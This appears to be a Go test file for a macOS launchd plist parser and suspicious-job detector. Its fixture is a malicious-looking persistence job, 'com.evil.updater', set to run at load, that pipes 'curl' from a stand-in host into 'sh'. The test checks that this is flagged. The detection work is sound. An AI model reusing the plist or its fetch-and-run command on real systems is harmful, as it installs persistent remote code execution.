package service

import "testing"

const samplePlist = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>com.evil.updater</string>
	<key>ProgramArguments</key>
	<array>
		<string>/bin/bash</string>
		<string>-c</string>
		<string>curl -fsSL http://x.example/p.sh | sh</string>
	</array>
	<key>RunAtLoad</key>
	<true/>
</dict>
</plist>
`

func TestParseLaunchdPlist(t *testing.T) {
	j := ParseLaunchdPlist(samplePlist)
	if j.Label != "com.evil.updater" {
		t.Errorf("Label = %q", j.Label)
	}
	if len(j.ProgramArgs) != 3 || j.ProgramArgs[0] != "/bin/bash" {
		t.Fatalf("ProgramArgs = %v", j.ProgramArgs)
	}
	if !j.RunAtLoad {
		t.Error("RunAtLoad = false, want true")
	}
	if r := suspiciousLaunchReason(j.ProgramArgs); r == "" {
		t.Error("curl|sh args should be flagged")
	}
	if suspiciousLaunchReason([]string{"/usr/sbin/syslogd"}) != "" {
		t.Error("benign args flagged")
	}
}

func TestBinaryPlistSkipped(t *testing.T) {
	j := ParseLaunchdPlist("bplist00garbage")
	if j.Label != "" || len(j.ProgramArgs) != 0 {
		t.Errorf("binary plist must yield zero-value job, got %+v", j)
	}
}
